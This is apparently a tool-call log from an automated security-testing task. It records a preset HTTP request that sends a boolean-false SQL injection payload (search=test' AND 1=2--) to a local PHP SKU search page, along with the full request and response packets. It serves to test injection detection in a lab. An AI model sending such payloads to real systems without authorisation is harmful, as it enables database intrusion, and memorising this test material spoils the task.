# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: sqli_boolean_false_payload
- **Call ID**: 3Ecduo8jP2Z5VGPmNbRoyCJiNpl

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: search=test' AND 1=2--
redirect-times: 3
show-request: "yes"
timeout: 15
url: http://127.0.0.1:8081/sku_search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_search.php)
[info] request packet (279 bytes):
POST /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 26
Content-Type: application/x-www-form-urlencoded

search=test%27+AND+1%3D2--
[info] remote 127.0.0.1:8081 is open
[info] dns: 169ns, connect: 225.995µs, server: 29.962011ms, total: 30.821742ms
[info] response: HTTP/1.1 200 OK (body size: 340)
[info] request packet [size:279] saved to /home/djx/yakit-projects/temp/http-request-3085292736.txt
[info] response packet [size:538] saved to /home/djx/yakit-projects/temp/http-response-1596613534.txt
[info] response packet (538 bytes):
HTTP/1.1 200 OK
Date: Wed, 03 Jun 2026 10:20:16 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
